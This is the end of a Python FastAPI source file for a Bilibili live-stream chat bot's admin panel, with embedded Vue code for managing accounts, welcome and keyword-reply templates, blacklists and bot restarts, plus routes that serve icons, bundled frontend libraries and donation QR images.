        const savingStreamer = ref(false);
        const streamerMsg = ref('');
        const streamerOk = ref(false);
        const showRoomDropdown = ref(false);
        const adminPass = ref('');
        const adminPassMsg = ref('');
        const adminPassOk = ref(false);
        async function loadUsers() {
            try {
                const res = await fetch('/api/users', {credentials: 'include'});
                if (!res.ok) return;
                const data = await res.json();
                const users = data.users || {};
                const list = [];
                for (const [uname, info] of Object.entries(users)) {
                    if (info.role === 'streamer' || info.role === 'user') {
                        list.push({username: uname, ...info, rooms: info.allowed_rooms || info.rooms || []});
                    }
                }
                streamers.value = list;
                // Also load admin users for the admin tab
                if (userRole.value === 'admin') {
                    loadAdminUsers();
                }
            } catch(e) { /* ignore */ }
        }
        function toggleStreamerRoom(roomId) {
            const idx = editStreamerRooms.value.indexOf(roomId);
            if (idx >= 0) editStreamerRooms.value.splice(idx, 1);
            else editStreamerRooms.value.push(roomId);
        }
        function editStreamer(s) {
            editStreamerUser.value = s.username;
            editStreamerPass.value = '';
            editStreamerRooms.value = [...(s.rooms || [])];
            showStreamerForm.value = 'edit';
        }
        async function saveStreamer() {
            if (!editStreamerUser.value) { streamerMsg.value = '请填写用户名'; streamerOk.value = false; return; }
            if (showStreamerForm.value === 'add' && !editStreamerPass.value) { streamerMsg.value = '请填写密码'; streamerOk.value = false; return; }
            savingStreamer.value = true;
            streamerMsg.value = '';
            try {
                const body = {
                    username: editStreamerUser.value,
                    role: 'streamer',
                    rooms: editStreamerRooms.value,
                };
                if (showStreamerForm.value === 'add' || editStreamerPass.value) {
                    body.password = editStreamerPass.value;
                }
                const res = await fetch('/api/users/update', {
                    method: 'POST', headers: {'Content-Type':'application/json'}, credentials: 'include',
                    body: JSON.stringify(body),
                });
                const data = await res.json();
                if (data.ok) {
                    streamerMsg.value = '✅ 保存成功';
                    streamerOk.value = true;
                    showStreamerForm.value = null;
                    editStreamerUser.value = ''; editStreamerPass.value = ''; editStreamerRooms.value = [];
                    await loadUsers();
                } else { streamerMsg.value = '❌ 保存失败'; streamerOk.value = false; }
            } catch(e) { streamerMsg.value = '❌ ' + e.message; streamerOk.value = false; }
            finally { savingStreamer.value = false; }
        }
        async function deleteStreamer(username) {
            if (!confirm(`确定删除主播账号「${username}」？`)) return;
            try {
                const res = await fetch(`/api/users/${username}`, {method: 'DELETE', credentials: 'include'});
                if (!res.ok) throw new Error('删除失败');
                await loadUsers();
            } catch(e) { alert(e.message); }
        }
        async function saveAdminPass() {
            if (!adminPass.value || adminPass.value.length < 4) { adminPassMsg.value = '密码至少4位'; adminPassOk.value = false; return; }
            adminPassMsg.value = '';
            try {
                const res = await fetch('/api/users/admin_password', {
                    method: 'POST', headers: {'Content-Type':'application/json'}, credentials: 'include',
                    body: JSON.stringify({password: adminPass.value}),
                });
                const data = await res.json();
                if (data.ok) {
                    adminPassMsg.value = '✅ 密码已更新';
                    adminPassOk.value = true;
                    adminPass.value = '';
                } else { adminPassMsg.value = '❌ 保存失败'; adminPassOk.value = false; }
            } catch(e) { adminPassMsg.value = '❌ ' + e.message; adminPassOk.value = false; }
        }

        function addKeywordRule() {
            if (!roomConfig.value.keyword_reply.rules) roomConfig.value.keyword_reply.rules = [];
            roomConfig.value.keyword_reply.rules.push({keywords: [], keywordsStr: "", reply: "", match_mode: "contains", allowedUidsStr: ""});
        }
        function removeKeywordRule(idx) {
            roomConfig.value.keyword_reply.rules.splice(idx, 1);
        }
        // ── UID欢迎模板弹窗 ──
        const showUidWelcomeModal = ref(false);
        const uidWelcomeEditEntries = ref([]);
        function openUidWelcomeModal() {
            const raw = roomConfig.value.features.welcome_templates_for_uids_entries || [];
            uidWelcomeEditEntries.value = raw.map(e => {
                const entry = JSON.parse(JSON.stringify(e));
                entry.allDay = (entry.time_start === 0 && entry.time_end === 23);
                return entry;
            });
            showUidWelcomeModal.value = true;
        }
        function closeUidWelcomeModal() {
            showUidWelcomeModal.value = false;
            uidWelcomeEditEntries.value = [];
        }
        function saveUidWelcomeModal() {
            roomConfig.value.features.welcome_templates_for_uids_entries =
                JSON.parse(JSON.stringify(uidWelcomeEditEntries.value.map(e => ({
                    uid: e.uid, template: e.template,
                    time_start: e.time_start || 0, time_end: e.time_end || 23,
                }))));
            closeUidWelcomeModal();
        }
        function addUidWelcomeTemplate() {
            if (!roomConfig.value.features.welcome_templates_for_uids_entries) roomConfig.value.features.welcome_templates_for_uids_entries = [];
            roomConfig.value.features.welcome_templates_for_uids_entries.push({uid: 0, template: ""});
        }
        function removeUidWelcomeTemplate(idx) {
            roomConfig.value.features.welcome_templates_for_uids_entries.splice(idx, 1);
        }
        // ── 关键词回复弹窗 ──
        const showKeywordModal = ref(false);
        const keywordEditRules = ref([]);
        function openKeywordModal() {
            keywordEditRules.value = JSON.parse(JSON.stringify((roomConfig.value.keyword_reply.rules || []).map(r => ({
                ...r,
                keywordsStr: r.keywordsStr || (r.keywords || []).join(", "),
                allowedUidsStr: r.allowedUidsStr || (r.allowed_uids || []).join(", "),
                time_start: r.time_start || 0,
                time_end: r.time_end || 23,
                allDay: (r.time_start === 0 && r.time_end === 23),
            }))));
            showKeywordModal.value = true;
        }
        function closeKeywordModal() {
            showKeywordModal.value = false;
            keywordEditRules.value = [];
        }
        function saveKeywordModal() {
            roomConfig.value.keyword_reply.rules = JSON.parse(JSON.stringify(keywordEditRules.value.map(r => ({
                ...r,
                time_start: r.time_start || 0,
                time_end: r.time_end || 23,
            }))));
            closeKeywordModal();
        }

        // ── 荣耀等级欢迎多模板弹窗 ──
        const showHonorWelcomeTplModal = ref(false);
        const honorWelcomeTplEntries = ref([]);
        function openHonorWelcomeTplModal() {
            honorWelcomeTplEntries.value = JSON.parse(JSON.stringify(roomConfig.value.features.honor_welcome_templates_list || []));
            honorWelcomeTplEntries.value.forEach(e => { if (e.time_start === 0 && e.time_end === 23) e.allDay = true; else e.allDay = false; });
            showHonorWelcomeTplModal.value = true;
        }
        function saveHonorWelcomeTplModal() {
            const valid = honorWelcomeTplEntries.value.filter(e => e.text && e.text.trim());
            roomConfig.value.features.honor_welcome_templates_list = valid.length ? valid.map(e => ({text: e.text, time_start: e.time_start || 0, time_end: e.time_end || 23})) : null;
            showHonorWelcomeTplModal.value = false;
        }

        // ── UID 黑名单弹窗 ──
        const showUidBlacklistModal = ref(false);
        const uidBlacklistEdit = ref([]);
        function openUidBlacklistModal() {
            uidBlacklistEdit.value = JSON.parse(JSON.stringify(roomConfig.value.features.uid_blacklist || []));
            uidBlacklistEdit.value.forEach(e => { if (e.time_start === 0 && e.time_end === 23) e.allDay = true; else e.allDay = false; });
            showUidBlacklistModal.value = true;
        }
        function closeUidBlacklistModal() {
            showUidBlacklistModal.value = false;
            uidBlacklistEdit.value = [];
        }
        function saveUidBlacklistModal() {
            const valid = uidBlacklistEdit.value.filter(e => e.uid && e.uid > 0);
            roomConfig.value.features.uid_blacklist = valid.length ? JSON.parse(JSON.stringify(valid.map(e => ({uid: e.uid, time_start: e.time_start || 0, time_end: e.time_end || 23})))) : null;
            closeUidBlacklistModal();
        }

        // ── 关键词屏蔽弹窗 ──
        const showKeywordFilterModal = ref(false);
        const keywordFilterEdit = ref([]);
        function openKeywordFilterModal() {
            keywordFilterEdit.value = JSON.parse(JSON.stringify(roomConfig.value.features.keyword_filter || []));
            keywordFilterEdit.value.forEach(e => { if (e.time_start === 0 && e.time_end === 23) e.allDay = true; else e.allDay = false; });
            showKeywordFilterModal.value = true;
        }
        function closeKeywordFilterModal() {
            showKeywordFilterModal.value = false;
            keywordFilterEdit.value = [];
        }
        function saveKeywordFilterModal() {
            const valid = keywordFilterEdit.value.filter(e => e.keyword && e.keyword.trim());
            roomConfig.value.features.keyword_filter = valid.length ? JSON.parse(JSON.stringify(valid.map(e => ({keyword: e.keyword.trim(), match_mode: e.match_mode, action: e.action, time_start: e.time_start || 0, time_end: e.time_end || 23})))) : null;
            closeKeywordFilterModal();
        }

        // ── 欢迎多模板弹窗 ──
        const showWelcomeTplModal = ref(false);
        const welcomeTplEntries = ref([]);
        function openWelcomeTplModal() {
            welcomeTplEntries.value = JSON.parse(JSON.stringify(roomConfig.value.features.welcome_templates_list || []));
            // 补齐 allDay 字段
            welcomeTplEntries.value.forEach(e => { if (e.time_start === 0 && e.time_end === 23) e.allDay = true; else e.allDay = false; });
            showWelcomeTplModal.value = true;
        }
        function saveWelcomeTplModal() {
            const valid = welcomeTplEntries.value.filter(e => e.text && e.text.trim());
            roomConfig.value.features.welcome_templates_list = valid.length ? valid.map(e => ({text: e.text, time_start: e.time_start || 0, time_end: e.time_end || 23})) : null;
            showWelcomeTplModal.value = false;
        }
        // ── 大航海欢迎多模板弹窗 ──
        const showGuardWelcomeTplModal = ref(false);
        const guardWelcomeTplEntries = ref({captain: [], commander: [], governor: []});
        function openGuardWelcomeTplModal() {
            const src = roomConfig.value.features.guard_welcome_templates_list || {};
            function load(lk) {
                const arr = JSON.parse(JSON.stringify(src[lk] || []));
                arr.forEach(e => { if (e.time_start === 0 && e.time_end === 23) e.allDay = true; else e.allDay = false; });
                return arr;
            }
            guardWelcomeTplEntries.value = {
                captain: load('captain'),
                commander: load('commander'),
                governor: load('governor'),
            };
            showGuardWelcomeTplModal.value = true;
        }
        function saveGuardWelcomeTplModal() {
            function save(lk) {
                return (guardWelcomeTplEntries.value[lk] || []).filter(e => e.text && e.text.trim()).map(e => ({text: e.text, time_start: e.time_start || 0, time_end: e.time_end || 23}));
            }
            const out = {};
            for (const lk of ['captain', 'commander', 'governor']) {
                const valid = save(lk);
                if (valid.length) out[lk] = valid;
            }
            roomConfig.value.features.guard_welcome_templates_list = Object.keys(out).length ? out : null;
            showGuardWelcomeTplModal.value = false;
        }
        function addGuardTpl(level) {
            if (!guardWelcomeTplEntries.value[level]) guardWelcomeTplEntries.value[level] = [];
            guardWelcomeTplEntries.value[level].push({text: '', time_start: 0, time_end: 23, allDay: true});
        }
        // ── 定时消息多模板弹窗 ──
        const showPeriodicTplModal = ref(false);
        const periodicTplEntries = ref([]);
        function openPeriodicTplModal() {
            periodicTplEntries.value = JSON.parse(JSON.stringify(roomConfig.value.features.periodic_messages_list || []));
            periodicTplEntries.value.forEach(e => { if (e.time_start === 0 && e.time_end === 23) e.allDay = true; else e.allDay = false; });
            showPeriodicTplModal.value = true;
        }
        function savePeriodicTplModal() {
            const valid = periodicTplEntries.value.filter(e => e.text && e.text.trim());
            roomConfig.value.features.periodic_messages_list = valid.length ? valid.map(e => ({text: e.text, time_start: e.time_start || 0, time_end: e.time_end || 23})) : null;
            showPeriodicTplModal.value = false;
        }
        // ── 签文多文本弹窗 ──
        const showFortuneTplModal = ref(false);
        const fortuneTypes = [
            {key: 'daiji', label: '大吉', placeholder: '今天运气爆棚！'},
            {key: 'zhongji', label: '中吉', placeholder: '运势不错~'},
            {key: 'xiaoji', label: '小吉', placeholder: '平稳的一天~'},
            {key: 'moji', label: '末吉', placeholder: '平淡是福~'},
            {key: 'xiong', label: '凶', placeholder: '今天低调行事~'},
            {key: 'daxiong', label: '大凶', placeholder: '吃顿好的安慰自己~'},
        ];
        const fortuneTplEntries = ref({daiji: [], zhongji: [], xiaoji: [], moji: [], xiong: [], daxiong: []});
        function openFortuneTplModal() {
            const src = roomConfig.value.custom_fortunes || {};
            const out = {};
            for (const ft of fortuneTypes) {
                const val = src[ft.key];
                if (Array.isArray(val)) {
                    out[ft.key] = JSON.parse(JSON.stringify(val));
                } else if (typeof val === 'string' && val) {
                    out[ft.key] = [val];
                } else {
                    out[ft.key] = [];
                }
            }
            fortuneTplEntries.value = out;
            showFortuneTplModal.value = true;
        }
        function saveFortuneTplModal() {
            const out = {};
            for (const ft of fortuneTypes) {
                const arr = (fortuneTplEntries.value[ft.key] || []).filter(t => t && t.trim());
                if (arr.length) {
                    out[ft.key] = arr;
                }
            }
            roomConfig.value.custom_fortunes = Object.keys(out).length ? out : {};
            showFortuneTplModal.value = false;
        }
        function addFortuneText(key) {
            if (!fortuneTplEntries.value[key]) fortuneTplEntries.value[key] = [];
            fortuneTplEntries.value[key].push('');
        }
        // ── 计算属性: 统计条数 ──
        const guardWelcomeTotal = computed(() => {
            const gwl = roomConfig.value.features.guard_welcome_templates_list || {};
            return (gwl.captain||[]).length + (gwl.commander||[]).length + (gwl.governor||[]).length;
        });
        const fortuneTotalEntries = computed(() => {
            const cf = roomConfig.value.custom_fortunes || {};
            return Object.values(cf).reduce((sum, arr) => sum + (Array.isArray(arr) ? arr.length : (arr ? 1 : 0)), 0);
        });

        // ── 预设模板管理 ──
        async function loadTemplates() {
            try {
                const res = await fetch('/api/templates', {credentials: 'include'});
                if (res.status === 401) { loggedIn.value = false; return; }
                if (!res.ok) return;
                const data = await res.json();
                llmTemplates.value = data.llm_templates || [];
                botTemplates.value = data.bot_templates || [];
            } catch(e) { /* ignore */ }
        }
        async function saveTemplate() {
            if (!templateFormName.value) { templateFormMsg.value = '请输入模板名称'; templateFormOk.value = false; return; }
            if (!templateFormImportRoom.value) { templateFormMsg.value = '请选择要导入的房间'; templateFormOk.value = false; return; }
            const ttype = showAddTemplate.value;
            if (!ttype) return;
            savingTemplate.value = true;
            templateFormMsg.value = '';
            try {
                // 从房间导入配置
                const configRes = await fetch(`/api/rooms/${templateFormImportRoom.value}/config`, {credentials: 'include'});
                if (!configRes.ok) {
                    const errText = await configRes.text().catch(() => '');
                    throw new Error('读取房间配置失败: ' + (errText || configRes.status));
                }
                const roomCfg = await configRes.json();
                let config = {};
                if (ttype === 'llm') {
                    // AI 配置是全局的（存于 _LLM_CONFIG_DICT），使用当前表单值
                    config = {
                        enabled: llmEnabled.value,
                        provider: llmProvider.value,
                        base_url: llmBaseUrl.value,
                        model: llmModel.value,
                        wake_word: llmWakeWord.value,
                        temperature: llmTemp.value,
                        top_p: llmTopP.value,
                        max_tokens: llmMaxTokens.value,
                        system_prompt: llmPrompt.value,
                        context: {
                            enabled: ctxEnabled.value,
                            mode: ctxMode.value,
                            content: ctxContent.value,
                            max_messages: ctxMaxMsg.value,
                        },
                    };
                    // API key：表单里如果是掩码则用真实值
                    if (llmApiKey.value && llmApiKey.value !== '********') {
                        config.api_key = llmApiKey.value;
                    } else if (llmApiKeyReal.value) {
                        config.api_key = llmApiKeyReal.value;
                    }
                } else {
                    // 机器人模板：不能只存 features —— 签文 / 关键词规则 / 冷却限流都在同级的其他字段里
                    config = window.AyabotBotTpl.pack(roomCfg);
                }
                const res = await fetch('/api/templates', {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify({type: ttype, name: templateFormName.value, config}),
                });
                if (!res.ok) throw new Error('保存失败');
                templateFormMsg.value = '✅ 模板已保存';
                templateFormOk.value = true;
                showAddTemplate.value = null;
                templateFormName.value = '';
                templateFormImportRoom.value = '';
                await loadTemplates();
            } catch(e) {
                templateFormMsg.value = '❌ ' + e.message;
                templateFormOk.value = false;
            } finally { savingTemplate.value = false; }
        }
        async function deleteTemplate(ttype, name) {
            if (!confirm(`确定删除模板「${name}」？`)) return;
            try {
                const res = await fetch('/api/templates', {
                    method: 'DELETE',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify({type: ttype, name}),
                });
                if (res.status === 401) { loggedIn.value = false; return; }
                let detail = '';
                try {
                    const body = await res.json();
                    if (body && body.error) detail = body.error;
                } catch (e) { /* 非 JSON 响应 */ }
                // 以前这里不看返回值：403/500 时列表重载后模板还在，
                // 用户以为「点了删除没反应」（或更糟：以为已经删了）
                if (!res.ok) throw new Error(detail || `HTTP ${res.status}`);
                templateFormMsg.value = `✅ 已删除模板「${name}」`;
                templateFormOk.value = true;
                setTimeout(() => { templateFormMsg.value = ''; }, 4000);
                await loadTemplates();
            } catch(e) {
                templateFormMsg.value = '❌ 删除失败：' + (e.message || e);
                templateFormOk.value = false;
            }
        }
        async function restartAllBots() {
            restartingAll.value = true;
            restartAllMsg.value = '';
            try {
                const res = await fetch('/api/restart_all_bots', {method: 'POST', credentials: 'include'});
                const data = await res.json();
                if (data.ok) {
                    restartAllMsg.value = `✅ 已触发 ${data.count} 个机器人重启`;
                    restartAllOk.value = true;
                } else {
                    restartAllMsg.value = '❌ 重启失败';
                    restartAllOk.value = false;
                }
            } catch(e) {
                restartAllMsg.value = '❌ ' + e.message;
                restartAllOk.value = false;
            } finally { restartingAll.value = false; }
        }
        async function restartSingleBot(roomId) {
            // ⚠️ `fetch` 对 4xx/5xx **不抛异常**。以前这里不看状态码就直接写
            // 「✅ 已触发重启」—— 后端返回 500（配置写错、进程起不来）时用户
            // 照样看到成功提示，然后疑惑「点了重启没反应」。
            try {
                const res = await fetch(`/api/rooms/${roomId}/restart`,
                    {method: 'POST', credentials: 'include'});
                if (res.status === 401) { loggedIn.value = false; return; }
                let detail = '';
                let warn = '';
                try {
                    const body = await res.json();
                    if (body && body.error) detail = body.error;
                    if (body && body.persist_warning) warn = body.persist_warning;
                } catch (e) { /* 非 JSON 响应 */ }
                if (!res.ok) throw new Error(detail || `HTTP ${res.status}`);
                roomSaveMsg.value = '✅ 已触发重启';
                roomSaveOk.value = true;
                await loadRooms();
                setTimeout(() => { roomSaveMsg.value = ''; }, 3000);
                // 「下次启动自动恢复」没记住：说清楚，否则下次打开软件房间是停的
                if (warn) alert(warn);
            } catch(e) {
                roomSaveMsg.value = '❌ 重启失败：' + (e.message || e);
                roomSaveOk.value = false;
            }
        }
        // ── 套用模板 ──
        async function applyTemplateToLlm() {
            const tpl = llmTemplates.value.find(t => t.name === applyLlmTemplate.value);
            if (!tpl) return;
            const c = tpl.config;
            llmEnabled.value = c.enabled ?? false;
            llmProvider.value = c.provider || 'openai';
            if (c.api_key) llmApiKey.value = c.api_key;
            llmBaseUrl.value = c.base_url || '';
            llmModel.value = c.model || '';
            llmWakeWord.value = c.wake_word || 'ayabot';
            llmTemp.value = c.temperature ?? 0.7;
            llmTopP.value = c.top_p ?? 0.9;
            llmMaxTokens.value = c.max_tokens ?? 150;
            llmPrompt.value = c.system_prompt || '';
            if (c.context) {
                ctxEnabled.value = c.context.enabled ?? true;
                ctxMode.value = c.context.mode || 'isolated';
                ctxContent.value = c.context.content || 'llm_only';
                ctxMaxMsg.value = c.context.max_messages ?? 10;
            }
            applyLlmTemplate.value = '';
            llmSaveMsg.value = '✅ 已套用模板，请点击保存生效';
            llmSaveOk.value = true;
        }
        async function applyTemplateToBot() {
            const tpl = botTemplates.value.find(t => t.name === applyBotTemplate.value);
            if (!tpl || !roomConfig.value) return;
            // features / 关键词规则 / 签文 / 冷却限流一起套；老模板只带 features 也能用
            window.AyabotBotTpl.applyToEditor(roomConfig.value, tpl.config);
            applyBotTemplate.value = '';
            applyTemplateMsg.value = '✅ 已套用模板，请点击保存';
            applyTemplateOk.value = true;
            setTimeout(() => { applyTemplateMsg.value = ''; }, 5000);
        }
        function botTplSummaryText(cfg) {
            const s = window.AyabotBotTpl.summary(cfg || {});
            const parts = [`${s.features} 项功能`];
            if (s.fortunes) parts.push(`签文 ${s.fortunes} 条`);
            if (s.keywords) parts.push(`关键词 ${s.keywords} 条`);
            if (s.legacy) parts.push('旧版模板');
            return parts.join(' · ');
        }

        // 启动时恢复会话（刷新页面不该再要求登录一次）。
        // 必须写在 setup 里 —— 放到外面的 <script> 里根本访问不到 restoreSession。
        restoreSession();

        return {showUpdateModal, updateChecking, updateError, updateData, checkUpdate, viewChangelog, showChangelog, changelogContent, renderMarkdown,
                updateNotice, openUpdateNotice, ignoreUpdate, silentCheckUpdate,
                loggedIn, loginUser, loginPass, loginErr, doLogin, doLogout, bootChecked,
                sessionExpired, reloginNow,
                tab, userRole,
                showUserMenu, showChangePwd, changePwdOld, changePwdNew, changePwdConfirm, changePwdNewUser, changePwdMsg, changePwdOk, changingPwd,
                // changePwdConfirm 之前漏了：v-model 绑定不到 ref，「再次输入新密码」
                // 既不会跟着清空，也不参与响应式（校验用的是 DOM 里的值，所以没出错只是脏）
                mustResetPwd,
                openChangePwd, doChangePwd,
                adminUsers, showUserForm, editingUser, userFormUsername, userFormPassword,
                userFormRole, userFormRooms, showUserRoomDropdown, savingUserForm, userFormMsg, userFormOk,
                openAddUser, editUser, saveUserForm, deleteUser, toggleUserRoom,
                rStart, rEnd, rType, ranking, errRanking, loadRanking, loadRankingAllTime,
                guardItems, guardTotals, loadGuards, fmtGuardTime,
                eUid, eName, eDate, eType, ePerCol, eColWidth, exportList, exportDates, exportCols, errExport, loadingExport,
                loadExport, gotoExport, loadUserDates, onUidInput, onModeChange,
                toggleDate, selectAllDatesInRange, clearSelectedDates, applyMultiDateExport,
                calStepMonth, dmStepMonth,
                pickDate, captureExport, eModeAll, eSelectedDates, eSelectedSet,
                // eDateLabel 漏了：模板里 `:value="eDateLabel"`，不返回就是 undefined，
                // 导出页的日期框永远是空的（选了哪天也看不见）。
                eDateLabel,
                eMergeGifts, exporting, startingRooms, fmtDateTime,
                showCalendar, calYear, calMonth, calDays, exportDatesSet,
                proxyImg, fmtTime, cardBgClass, guardLabel, guardBadgeClass,
                delDate, delResult, confirmDelete, bgDeadLabel,
                statsBusy, statsMsg, statsOk, statsRows, statsDirty, statsCheck, statsRepair,
                xmlFiles, xmlBusy, xmlPreview, xmlMsg, xmlMsgOk, xmlError, xmlImports,
                xmlSkipOverlap, onXmlFilesPicked, xmlDryRun, xmlDoImport,
                loadXmlImports, xmlUndoImport, fmtDay, fmtRange, xmlFileInput,
                roomApiEnabled, roomApiUrl, roomApiFullKey, roomApiBusy,
                apiMsg, apiMsgOk, loadRoomApiConfig, toggleRoomApi, regenerateRoomApiKey, copyText,
                danmakuRows, danmakuErr, danmakuOffset, danmakuLimit, danmakuTotal, danmakuPage,
                loadDanmakuLog, clearDanmakuLog, fmtDanmakuTime, loadDmDates, dmToggleDate, dmExportSelected, dmCalDays, dmCalYear, dmCalMonth, dmShowCal, dmSelectedDates, dmDates, dmDatesSet, dmAsc,
                // 同上：模板里靠这两个显示「(起始 ~ 结束)」，不返回就永远不显示
                dmDateFrom, dmDateTo,
                llmEnabled, llmProvider, llmApiKey, llmBaseUrl, llmModel, llmPrompt,
                showMsTip, msPicked, applyModelScope,
                llmWakeWord, llmTemp, llmTopP, llmMaxTokens,
                llmSaveMsg, llmSaveOk, llmTestText, llmTestResp,
                ctxEnabled, ctxMode, ctxContent, ctxMaxMsg,
                saveLlmConfig, testLlm, loadLlmConfig,
                cfgRoomId, cfgAnchorUid, cfgWelcomeCd, cfgThanksCd,
                cfgSendInterval, cfgRetry, cfgMaxQueue, cfgReplyDelay,
                cfgWelcomeOn, cfgThanksOn, cfgBlindboxOn, cfgGuardOn, cfgConnectedMsg,
                cfgWelcomeTmpl, cfgThanksTmpl, cfgGuardCaptain, cfgGuardCommander, cfgGuardGovernor, cfgGuardDefault, cfgConnMsg,
                cfgPeriodicOn, cfgPeriodicInterval, cfgPeriodicTmpl,
                cfgHost, cfgPort,
                cfgSaveMsg, cfgSaveOk, loadGeneralConfig,
                restartMsg, restartOk, restartService,
                selectedRoom, roomSubTab, roomSubTabs, newRoomAccount, selectedRoomAccount,
                selectRoom, goBackRoomList, assignAccountToRoom, toggleCreateRoom, toggleNewAccount, goRelogin, downloadUrl, downloadJson, importJsonFile, exportRoomConfig, importRoomConfig, afterImportLlm,
                selectRoomSubTab, accountAssignMsg, accountAssignOk, accountRestarting, assignAccountAndRestart,
                onSortChange,
                startEditRoomName, saveRoomName, editingRoomName, roomNameEdit,
                rooms, showCreateRoom, newRoomUid, newRoomName, newRoomAnchorName, newRoomPort, newRoomDisplayId,
                creatingRoom, createRoomMsg, createRoomOk, createRoom,
                startRoom, stopRoom, deleteRoom, editRoomConfig, saveRoomConfig, editingRoom, roomConfig,
                roomSaveMsg, roomSaveOk,
                accounts, showNewAccount, newAccountUid, accountLoggingIn, accountQrImage,
                accountQrState, accountQrError, startAccountLogin, refreshAccount, deleteAccount,
                loadAccounts, loadRooms, refreshQrCode,
                editingNickname, startEditNickname, saveNickname, verifyAccount,
                verifyQueue, verifyingAll, verifyAllAccounts,
                streamers, allRooms, showStreamerForm, editStreamerUser, editStreamerPass,
                editStreamerRooms, savingStreamer, streamerMsg, streamerOk,
                loadUsers, saveStreamer, editStreamer, deleteStreamer, toggleStreamerRoom, showRoomDropdown,
                addUidWelcomeTemplate, removeUidWelcomeTemplate,
                loadBotLog, clearBotLog, botLogContent, logLevel, logContainer,
                showUidWelcomeModal, uidWelcomeEditEntries, openUidWelcomeModal, closeUidWelcomeModal, saveUidWelcomeModal,
                showKeywordModal, keywordEditRules, openKeywordModal, closeKeywordModal, saveKeywordModal,
                showWelcomeTplModal, welcomeTplEntries, openWelcomeTplModal, saveWelcomeTplModal,
                showGuardWelcomeTplModal, guardWelcomeTplEntries, openGuardWelcomeTplModal, saveGuardWelcomeTplModal, addGuardTpl,
                showHonorWelcomeTplModal, honorWelcomeTplEntries, openHonorWelcomeTplModal, saveHonorWelcomeTplModal,
                showUidBlacklistModal, uidBlacklistEdit, openUidBlacklistModal, closeUidBlacklistModal, saveUidBlacklistModal,
                showKeywordFilterModal, keywordFilterEdit, openKeywordFilterModal, closeKeywordFilterModal, saveKeywordFilterModal,
                showPeriodicTplModal, periodicTplEntries, openPeriodicTplModal, savePeriodicTplModal,
                showFortuneTplModal, fortuneTypes, fortuneTplEntries, openFortuneTplModal, saveFortuneTplModal, addFortuneText,
                guardWelcomeTotal, fortuneTotalEntries,
                llmTemplates, botTemplates, showAddTemplate, templateFormName, templateFormImportRoom,
                savingTemplate, templateFormMsg, templateFormOk, newRoomLlmTemplate, newRoomBotTemplate,
                restartingAll, restartAllMsg, restartAllOk,
                loadTemplates, saveTemplate, deleteTemplate, restartAllBots, restartSingleBot,
                applyLlmTemplate, applyBotTemplate, applyTemplateMsg, applyTemplateOk,
                applyTemplateToLlm, applyTemplateToBot, botTplSummaryText,
                configSections, toggleSection};
    }
}).mount('#app');
</script>
<script>
/* 启动自检：Vue 没加载 / 没挂载成功时给出明确提示（否则 v-cloak 会让页面一片空白） */
(function () {
    function bootFail() {
        var app = document.getElementById('app');
        if (app && app.__vue_app__) return;
        var box = document.getElementById('bootfail');
        if (box) { box.style.display = 'block'; }
        if (app) { app.style.display = 'none'; }
    }
    if (typeof Vue === 'undefined') { bootFail(); return; }
    setTimeout(bootFail, 4000);
})();
</script>
</body>
</html>
"""

# 注入版本号（从 VERSION 文件读取，一处修改全局同步）
INDEX_HTML = INDEX_HTML.replace("__AYABOT_VERSION__", _APP_VERSION)


@app.get("/", response_class=HTMLResponse)
async def index():
    return INDEX_HTML


@app.get("/favicon.ico")
async def favicon():
    """站点图标 = 软件图标（figs/favicon.ico，随 exe 一起打包）。"""
    for name, media in (("favicon.ico", "image/x-icon"), ("icon-web.png", "image/png"),
                        ("icon.png", "image/png")):
        path = _figs_path(name)
        if path is not None and path.exists():
            return FastResponse(content=path.read_bytes(), media_type=media,
                                headers={"Cache-Control": "public, max-age=86400"})
    return Response(status_code=204)


@app.get("/icon-192.png")
async def web_icon_192():
    """导航栏 / iOS 添加到主屏用的图标。"""
    for name in ("icon-web.png", "icon.png"):
        path = _figs_path(name)
        if path is not None and path.exists():
            return FastResponse(content=path.read_bytes(), media_type="image/png",
                                headers={"Cache-Control": "public, max-age=86400"})
    return Response(status_code=204)


# ── 打赏二维码 ──


def _figs_path(name: str) -> Path:
    """在 PyInstaller 冻结模式和正常模式下查找 figs/ 目录下的文件。"""
    if getattr(sys, 'frozen', False) and hasattr(sys, '_MEIPASS'):
        p = Path(sys._MEIPASS) / "figs" / name
        if p.exists():
            return p
    p = Path(__file__).resolve().parent.parent.parent / "figs" / name
    return p


# ── 前端第三方库（本地内置） ──
# 以前 vue / chart.js / tailwind 都从 unpkg、jsdelivr 拉，国内网络常有连不上或超时的情况。
# unpkg 一旦失败，Vue 根本没挂载，用户看到的就是整页「{{ }}」裸模板（v-if 也不生效），
# 但机器人后台照常在跑 —— 所以必须本地内置，不再依赖任何 CDN。

_VENDOR_MEDIA = {
    ".js": "application/javascript; charset=utf-8",
    ".css": "text/css; charset=utf-8",
}


def _vendor_path(name: str) -> Path:
    """查找 app/web/vendor/ 下的前端库（冻结模式与源码模式都能找到）。"""
    name = Path(name).name  # 只允许单层文件名，防目录穿越
    if getattr(sys, 'frozen', False) and hasattr(sys, '_MEIPASS'):
        p = Path(sys._MEIPASS) / "app" / "web" / "vendor" / name
        if p.exists():
            return p
    return Path(__file__).resolve().parent / "vendor" / name


@app.get("/vendor/{name}")
async def vendor_asset(name: str):
    """本地内置的前端库。名字带版本号查询串（?v=1.2.6）可放心长缓存。"""
    p = _vendor_path(name)
    media = _VENDOR_MEDIA.get(p.suffix, "application/octet-stream")
    if not p.exists():
        return Response(status_code=404)
    return FastResponse(content=p.read_bytes(), media_type=media,
                        headers={"Cache-Control": "public, max-age=31536000, immutable"})


@app.get("/figs/alipay.jpg")
async def alipay_qr():
    p = _figs_path("alipay.jpg")
    if p.exists():
        return FastResponse(content=p.read_bytes(), media_type="image/jpeg")
    return Response(status_code=404)


@app.get("/figs/wechat.png")
async def wechat_qr():
    p = _figs_path("wechat.png")
    if p.exists():
        return FastResponse(content=p.read_bytes(), media_type="image/png")
    return Response(status_code=404)


if __name__ == "__main__":
    logging.basicConfig(level=logging.INFO)
    uvicorn.run(app, host="0.0.0.0", port=8000)